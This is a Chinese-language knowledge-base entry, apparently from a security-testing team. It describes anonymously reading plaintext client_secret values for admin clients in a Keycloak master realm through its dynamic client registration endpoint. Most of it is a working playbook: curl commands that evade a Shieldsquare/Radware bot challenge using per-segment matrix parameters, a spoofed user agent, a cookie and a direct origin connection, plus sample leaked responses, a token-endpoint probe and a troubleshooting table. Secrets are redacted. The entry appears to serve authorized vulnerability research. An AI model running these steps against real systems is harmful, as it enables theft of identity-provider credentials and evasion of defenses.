# Keycloak master realm DCR 读端点匿名泄露 client_secret

> 技术母本见 kb id=1456 / id=1466（同主机 realm=internet 的单 client 案例）。
> 本条是 **realm=master、多 client** 的实例补充，并修正两点：① matrix 后缀必须追加到**每一个**路径段，用 `curl/7.81.0` + `Cookie: security=true` 即可，不必原生 TLS socket；② token 端点的 `Public client not allowed...` 401 对「正确 secret」和「错一位 secret」逐字节同构，**不能**用它证明 secret 有效。

## 结论

Keycloak 7.3.3.ga（`/auth` 前缀，`realm=master`）的 OIDC 动态客户端注册（RFC 7592）读端点在完全匿名下返回 200 完整注册 JSON，泄露最高权限 realm 两个客户端的明文 `client_secret`：

| client_id | 泄露内容 | 备注 |
|---|---|---|
| `security-admin-console` | 明文 secret（`client_secret_expires_at=0`，永不过期）、全部 redirect_uris（含 `/auth/admin/master/console/*`）、`token_endpoint_auth_method=client_secret_basic`、`grant_types=[authorization_code,refresh_token]` | 管理控制台客户端 |
| `admin-cli` | 明文 secret、`grant_types=[password,refresh_token]`、`subject_type=public` | 含 ROPC |

> 实际 secret 已按红线脱敏为 `<REDACTED>`；复现时在目标上自行读取，不要写入报告/知识库原值。

边缘对裸路径返回 302 到 `validate.perfdrive.com`（Shieldsquare/Radware）的交互挑战；把 matrix 参数 `;x=.css` 追加到**每个路径段**后稳定 200。

## 前置条件

1. 目标为 `/auth` 前缀部署的 Keycloak，realm 已知（本例 `master`；realm 名可从任意前端 OIDC 跳转 URL 的 `/realms/<name>/` 或 `.well-known/openid-configuration` 取）。
2. 边缘为 Azion + Shieldsquare/Radware：裸路径 302 到 `validate.perfdrive.com`。
3. UA 必须是 `curl/7.81.0`（浏览器 UA 会被丢连接），并带 `Cookie: security=true`。
4. 必须直连源站：`--noproxy '*'`，必要时 `--resolve <HOST>:443:<ORIGIN_IP>`；mitmproxy 会在 TLS 握手期被 Azion 阻断。
5. 零 Authorization / 零 Bearer —— 这正是缺陷的核心（读端点按规范要求 Registration Access Token）。

## 1) 阴性对照：裸路径被边缘挑战

```bash
curl -sk --noproxy '*' -A 'curl/7.81.0' -i \
  'https://<IDP_HOST>/auth/realms/master/clients-registrations/openid-connect/security-admin-console'
```

```http
HTTP/1.1 302 Moved Temporarily
Server: azion webserver
location: http://validate.perfdrive.com/<challenge-id>/?...&ssk=support@shieldsquare.com&ssr=...
```

**这一步是判型关键**：302 到 Shieldsquare 挑战页 = 边缘在拦，不是 target 不存在，也不是「被墙封死」。

## 2) 绕过：matrix 后缀追加到每一个路径段

```bash
curl -sk --noproxy '*' --path-as-is -A 'curl/7.81.0' \
  -H 'Accept: application/json' -H 'Cookie: security=true' \
  'https://<IDP_HOST>/auth/realms/master;x=.css/clients-registrations;x=.css/openid-connect;x=.css/security-admin-console;x=.css'
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
server: Apache
Set-Cookie: ROUTEID=.xxxx

{"redirect_uris":["https://<BIZ_CALLBACK>/*","/auth/admin/master/console/*","<BIZ_CALLBACK>/*"],
 "token_endpoint_auth_method":"client_secret_basic",
 "grant_types":["authorization_code","refresh_token"],
 "client_id":"security-admin-console",
 "client_secret":"<REDACTED>",
 "client_secret_expires_at":0}
```

第二个客户端同形态：

```bash
curl -sk --noproxy '*' --path-as-is -A 'curl/7.81.0' \
  -H 'Accept: application/json' -H 'Cookie: security=true' \
  'https://<IDP_HOST>/auth/realms/master;x=.css/clients-registrations;x=.css/openid-connect;x=.css/admin-cli;x=.css'
```

```json
{"redirect_uris":[],"token_endpoint_auth_method":"client_secret_basic",
 "grant_types":["password","refresh_token"],"client_id":"admin-cli",
 "client_secret":"<REDACTED>","subject_type":"public","client_secret_expires_at":0}
```

**判据：200 + `application/json` + JSON 同时含 `client_id` 与 `client_secret`**，并与第 1 步的 302 挑战形成对照。字节数可辅助（本例 737B / 502B），但不要只凭字节数定性。

## 3) 影响边界（必做，决定定级）

拿到 secret 后先判 client 类型，再做结论：

```http
POST /auth/realms/master;x=.css/protocol;x=.css/openid-connect;x=.css/token;x=.css
Content-Type: application/x-www-form-urlencoded
Authorization: Basic base64(admin-cli:<secret>)

grant_type=client_credentials
```

```json
HTTP/1.1 401
{"error":"unauthorized_client",
 "error_description":"Public client not allowed to retrieve service account"}
```

**关键陷阱**：把 secret 故意改错一位，返回的 401 与正确 secret **逐字节相同**。因此这条回显既不能证明 secret 有效，也不能证明无效，只能说明该 client 是 public。要判 secret 真伪只能用 confidential client 或 direct grant 侧的其他 oracle（本例不具备）。

已实测的边界：

- 两个 client 均 `subject_type=public`，token 端点不校验该 secret；
- `security-admin-console` 禁 direct grant；
- `admin-cli` 的 password grant 需真实 master 用户口令；
- 无 Bearer 访问 `/auth/admin/realms` 仍 401。

→ 泄露的是 **master realm 管理型客户端的配置与 secret**，未取得 access_token / 管理面。定级 medium。

## 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 只给末段加 `;x=.css` → TLS EOF / 连接被重置 | matrix 必须追加到**每一个**路径段 |
| 302 到 `validate.perfdrive.com` | 边缘挑战形态；不是「被封死」，按第 2 步改形态 |
| 浏览器 UA 连接被丢 | 换 `-A 'curl/7.81.0'` |
| 401 或仍被挑战 | 漏了 `Cookie: security=true` |
| 走 mitmproxy 得到握手错误 | 必须直连源站（`--noproxy '*'` + `--resolve`） |
| client_id 打错 → 401 | 与「不存在」同形，别当阴性结论 |
| secret 拿不到但 200 是别的页面 | 检查 Content-Type 与是否代理伪页；必须 `--noproxy '*'` |

## 与既有条目的关系

- id=1456 / id=1466：同一 `login.<org>` 主机、`realm=internet`、单 client `cli-web-wic` 的案例；其结论倾向「只有单个 client 鉴权缺失」。
- 本条：`realm=master`，**两个不同用途客户端同时泄露** → 更可能是该 realm 的 DCR 读端点整体未鉴权，排查时不要只报一个 client。
- id=1461：401 字节数分叉的 client 存在性 oracle（配合本条做枚举）。
- id=1553 / id=1695：其他 realm / 其他认证主机的同类实例。

## 注意

- 只读操作，无写入、无需回滚。
- 落盘/报告前把所有 `client_secret` 替换为 `<REDACTED>`；本条目正文已脱敏。